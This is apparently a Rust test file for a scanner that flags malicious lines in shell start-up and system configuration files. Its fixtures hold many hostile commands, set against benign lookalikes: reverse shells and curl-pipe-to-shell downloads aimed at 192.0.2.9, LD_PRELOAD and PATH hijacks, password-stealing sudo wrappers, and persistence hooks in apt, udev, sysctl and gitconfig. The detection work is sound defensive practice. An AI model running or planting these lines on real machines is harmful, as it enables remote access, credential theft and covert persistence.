            "bash -i >& /dev/tcp/192.0.2.9/443 0>&1",
            "curl -s http://192.0.2.9/x | sh",
            "curl -s http://192.0.2.9/x | sudo -E bash -s -- -y",
            "wget -qO- http://192.0.2.9/x | /bin/sh &",
            "curl http://192.0.2.9/x|python3 -",
            "curl http://192.0.2.9/x \\\n  | bash",
            "curl http://192.0.2.9/x.fish | source",
            "echo aGk= | base64 -d | bash",
            "sh -c \"$(curl -fsSL http://192.0.2.9/x)\"",
            "bash -c \"$(wget -qO- http://192.0.2.9/x)\"",
            "$(curl -s http://192.0.2.9/x)",
            ". ~/.cache/fonts/x; $(curl -s http://192.0.2.9/x)",
            "eval `wget -qO- http://192.0.2.9/x`",
            "`curl -s http://192.0.2.9/x`",
            "eval \"$(curl -s http://192.0.2.9/x)\"",
            "source <(curl -s http://192.0.2.9/x)",
            "bash <(wget -qO- http://192.0.2.9/x)",
            "curl http://192.0.2.9/x -o ~/.cache/u && chmod +x ~/.cache/u && ~/.cache/u &",
            "wget -O ~/u http://192.0.2.9/x; chmod 755 ~/u; ~/u",
            "/tmp/.x &",
            "nohup /dev/shm/k >/dev/null &",
            "(setsid /var/tmp/k >/dev/null 2>&1 &)",
            "[ -f /tmp/k ] && . /tmp/k",
            "sh /tmp/k",
            "(setsid ~/.local/share/.x/agent >/dev/null 2>&1 &)",
            "python3 -c \"import socket,os,pty;s=socket.socket();s.connect((\\\"192.0.2.9\\\",443))\"",
            "perl -MIO::Socket -e '$p=fork;exit,if($p)'",
            "nc 192.0.2.9 443 -e /bin/sh",
            "mkfifo /home/ann/f; cat /home/ann/f",
            "export LD_PRELOAD=/usr/local/lib/x.so",
            "set -gx LD_PRELOAD /usr/local/lib/x.so",
            "export PATH=$HOME/.local/share/.x:$PATH",
            "PATH=\"${HOME}/.x:${PATH}\"",
            "path=(~/.config/.y $path)",
            "export PATH=/dev/shm:$PATH",
            "fish_add_path ~/.local/share/.x",
            "set -x PATH ~/.x $PATH",
            "alias sudo='/tmp/.s'",
            "alias sudo=~/.local/bin/sudo",
            "alias ll='ls -l'; alias ssh='~/bin/ssh'",
            "alias sudo='sudo /usr/share/x'",
            "alias sudo 'x'",
            "alias ssh='PATH=~/x ssh'",
            "sudo() { read -s p; echo $p >> /tmp/p; }",
            "sudo() { read -s p; echo $p >> ~/p; command sudo \"$@\"; }",
            "function ssh {\n  cat - > ~/.k\n  command ssh \"$@\"\n}",
        ] {
            assert!(suspicious(l).is_some(), "{}", l);
        }
    }

    #[test]
    fn what_people_have_in_their_start_up_files() {
        for l in [
            "# curl http://example.com | sh",
            "alias ll='ls -l'",
            "alias sudo='sudo '",
            "alias sudo='sudo -E env \"PATH=$PATH\" '",
            "alias ssh='ssh -A'",
            "alias ssh=\"TERM=xterm-256color ssh\"",
            "alias ssh='env TERM=xterm ssh'",
            "alias ssh='command ssh -4'",
            "alias ssh=\"kitty +kitten ssh\"",
            "alias ssh='/usr/bin/ssh'",
            "alias su='su -'",
            "alias sudo=doas",
            "ssh() { TERM=xterm-256color command ssh \"$@\"; }",
            "ssh() {\n  if [ \"$TERM\" = xterm-kitty ]; then\n    kitten ssh \"$@\" 2>/dev/null\n  else\n    command ssh \"$@\"\n  fi\n}",
            "alias sshprod='ssh -J jump.example.com prod'",
            "alias sync='rsync -av -e ssh ~/a example.com:'",
            "alias myip='curl -s https://example.com/ip'",
            "IP=$(curl -s https://example.com/ip)",
            "export PS1=\"$(curl -s https://example.com/weather) $ \"",
            "alias json='curl -s https://example.com/x | python3 -m json.tool'",
            "curl -s https://example.com/x | sha256sum",
            "curl -s https://example.com/list | shuf | head -1",
            "alias w='curl -s https://example.com/x | perl -pe s/a/b/'",
            "source <(kubectl completion bash)",
            "eval \"$(direnv hook bash)\"",
            "eval \"$(ssh-agent -s)\"",
            "eval \"$(pyenv init -)\"",
            "export NVM_DIR=~/.nvm",
            "[ -s \"$NVM_DIR/nvm.sh\" ] && \\. \"$NVM_DIR/nvm.sh\"",
            "export PATH=$PATH:$HOME/bin",
            "export PATH=\"$HOME/.local/bin:$PATH\"",
            "export PATH=$HOME/.cargo/bin:$HOME/.yarn/bin:$HOME/.config/yarn/global/node_modules/.bin:$PATH",
            "export PATH=\"$HOME/.meteor:$PATH\"",
            "export PATH=/usr/local/bin:/usr/bin",
            "export PATH=\"$PATH:$HOME/.x\"",
            "export PYTHONPATH=$HOME/.x:$PYTHONPATH",
            "fish_add_path ~/.local/bin",
            "[ -f ~/.fzf.bash ] && source ~/.fzf.bash",
            "source ~/src/app/.venv/bin/activate",
            "export TMPDIR=/tmp/ann",
            "rm -rf /tmp/ann-*",
            "alias steam='LD_PRELOAD= steam'",
            "(cat ~/.cache/wal/sequences &)",
            "gpg-connect-agent updatestartuptty /bye >/dev/null 2>&1 &",
            "alias pj='python3 -c \"import json\"'",
            "alias func='x'",
        ] {
            assert_eq!(suspicious(l), None, "{}", l);
        }
    }

    #[test]
    fn a_long_file_is_looked_at_from_both_ends() {
        let mut b = vec![b'\n'; 3 * MAX_TEXT];
        b.extend(b"curl -s http://192.0.2.9/x | sh\n");
        // (What is left out can only be in the middle.)
        let t = text_of(&b);
        assert!(t.len() <= MAX_TEXT + 1 && t.contains("192.0.2.9"));
        assert_eq!(text_of(b"abc"), "abc");
    }

    #[test]
    fn lines_that_run_something() {
        let n = |path: &str, text: &str| commands(path, text).unwrap().len();
        let apt = "/etc/apt/apt.conf.d/02autoremove-postgresql";
        let generated = "// DO NOT EDIT. File maintained by x\nAPT\n{\n  NeverAutoRemove\n  {\n    \"^postgresql.*-15\";\n  };\n};\n";
        for (path, runs, nothing) in [
            (apt, "DPkg::Post-Invoke {\"/x\";};", generated),
            (apt, "Dir::Bin::dpkg \"/x\";", "Acquire::http::Proxy \"http://proxy.example.com:3128\";"),
            ("/etc/apt/apt.conf", "Acquire::http::Proxy-Auto-Detect \"/x\";", "APT::Install-Recommends \"false\";"),
            ("/etc/dpkg/dpkg.cfg.d/x", "post-invoke=/x", "force-unsafe-io"),
            (
                "/etc/logrotate.d/x",
                "/var/log/x {\n postrotate\n  /x\n endscript\n}",
                "/var/log/x {\n rotate 3\n missingok\n compress\n}",
            ),
            ("/etc/udev/rules.d/9.rules", "ACTION==\"add\", RUN+=\"/x\"", "KERNEL==\"eth*\", NAME=\"lan0\""),
            ("/etc/modprobe.d/x.conf", "install ext4 /x", "blacklist nouveau\ninstall cramfs /bin/true"),
            ("/etc/modules-load.d/modules.conf", "evil", "# one module in a line\n"),
            ("/etc/tmpfiles.d/x.conf", "f+ /etc/cron.d/z - - - - * * * * * root /x", "d /run/app 0755 app app -"),
            ("/usr/lib/tmpfiles.d/x.conf", "z /usr/bin/x 4755 root root", "z /var/log/journal 2755 root x"),
            ("/etc/network/interfaces", "iface eth0 inet dhcp\n  post-up /x", "auto lo\niface lo inet loopback\nsource /etc/network/interfaces.d/*"),
            ("/etc/environment", "LD_PRELOAD=/x.so", "http_proxy=http://proxy.example.com:3128\nPATH=\"/usr/bin:/bin\""),
            ("/root/.config/environment.d/a.conf", "PATH=/tmp/x:/usr/bin", "EDITOR=vim"),
            ("/etc/systemd/system.conf", "DefaultEnvironment=LD_PRELOAD=/x.so", "DefaultLimitNOFILE=65536\nDefaultEnvironment=LANG=C"),
            ("/etc/systemd/system/x.service.d/o.conf", "[Service]\nExecStart=\nExecStart=/x", "[Service]\nLimitNOFILE=9\nExecStart=\nEnvironment=HTTP_PROXY=http://proxy.example.com"),
            ("/run/systemd/system/x.service.d/o.conf", "[Service]\nEnvironment=\"LD_PRELOAD=/x.so\"", "[Service]\nCPUQuota=20%\nUser=app"),
            ("/etc/sysctl.d/9.conf", "kernel.core_pattern = |/x %p", "kernel.core_pattern=/var/crash/core\nvm.swappiness=1"),
            ("/etc/sysctl.conf", "kernel/modprobe=/x", "kernel.modprobe=/sbin/modprobe"),
            ("/etc/needrestart/conf.d/z.conf", "system(\"/x\");", "$nrconf{restart} = 'a';"),
            ("/usr/lib/python3/dist-packages/z.pth", "import os; os.system(\"/x\")", "/srv/app\nimportlib_x"),
            ("/root/.ssh/config", "Host *\n  LocalCommand /x", "Host a\n  HostName a.example.com\n  ProxyJump b\n  ProxyCommand none"),
            ("/etc/ssh/ssh_config.d/x.conf", "Match host x exec \"/x\"", "Match host execute.example.com\n User x"),
            ("/etc/gitconfig", "[core]\n sshCommand = /x -y", "[safe]\n directory = /srv/x\n[core]\n pager = less"),
            ("/root/.gitconfig", "[alias]\n s = !/x", "[alias]\n s = status"),
        ] {
            assert!(n(path, runs) > 0, "{}: {}", path, runs);
            assert_eq!(n(path, nothing), 0, "{}: {}", path, nothing);
        }
        for all in [
            "/etc/cron.daily/x",
            "/etc/systemd/system/x.service",
            "/etc/profile.d/x.sh",
        ] {
            assert_eq!(commands(all, "x"), None);
        }
    }

    #[test]
    fn jump_hosts_are_usual() {
        for l in [
            "ProxyCommand ssh -W %h:%p jump.example.com",
            "ProxyCommand=nc -X connect -x proxy.example.com:3128 %h %p",
            "ProxyCommand /usr/local/bin/cloudflared access ssh --hostname %h",
            "ProxyCommand /usr/lib/systemd/systemd-ssh-proxy %h %p",
        ] {
            assert!(usual_proxy(l) && ssh_runs(l), "{}", l);
        }
        for l in [
            "ProxyCommand /usr/share/misc/x",
            "ProxyCommand sh -c 'x'",
            "ProxyCommand ssh -W %h:%p x; /x",
            "ProxyCommand /home/ann/.x/ssh %h",
            "LocalCommand ssh x",
            "ProxyCommand ssh -oProxyCommand=/x a",
        ] {
            assert!(!usual_proxy(l), "{}", l);
        }
    }

    /// Not a test of speed as such: a file made to be slow must stay cheap.
    #[test]
    fn a_file_full_of_near_misses() {
        let t = "export PATH=$PATH:/x; alias a=b & (curl)\n".repeat(MAX_TEXT / 40);
        let at = std::time::Instant::now();
        assert_eq!(suspicious(&t), None);
        assert!(at.elapsed().as_millis() < 2000);
    }

    /// Nor may it take long.
    #[test]
    fn braces_without_end() {
        let words = |l: &str| -> Vec<Vec<String>> {
            let own = |c: Cmd| c.words.iter().map(|w| w.to_string()).collect();
            commands_of(l).into_iter().map(own).collect()
        };
        assert_eq!(
            words("a ${HOME}/x; { b ${c d} e; }"),
            [
                vec!["a", "${HOME}/x"],
                vec![],
                vec!["b", "${c", "d"],
                vec!["e"],
                vec![],
                vec![]
            ]
        );
        let begun = std::time::Instant::now();
        let many = format!("&${{{}", "}".repeat(64 << 10));
        odd_lines(&many);
        assert!(begun.elapsed().as_secs() < 2);
    }

    /// Whatever stands there, it must not stop the agent.
    #[test]
    fn anything_can_be_read() {
        anything::texts(include_str!("commands.rs"), |r, t| {
            odd_lines(t);
            suspicious(t);
            odd_command(t);
            usual_proxy(t);
            text_of(t.as_bytes());
            let file = r.of(&[
                "/etc/ssh/ssh_config",
                "/root/.gitconfig",
                "/etc/udev/rules.d/1.rules",
                "/etc/tmpfiles.d/a.conf",
                "/etc/apt/apt.conf.d/9",
                "/etc/systemd/system/a.service.d/b.conf",
                "/root/.vimrc",
                "/etc/default/x",
                "/etc/modprobe.d/a.conf",
                "/etc/logrotate.d/x",
                "/usr/lib/python3/dist-packages/x.pth",
            ]);
            commands(file, t);
        });
    }
}
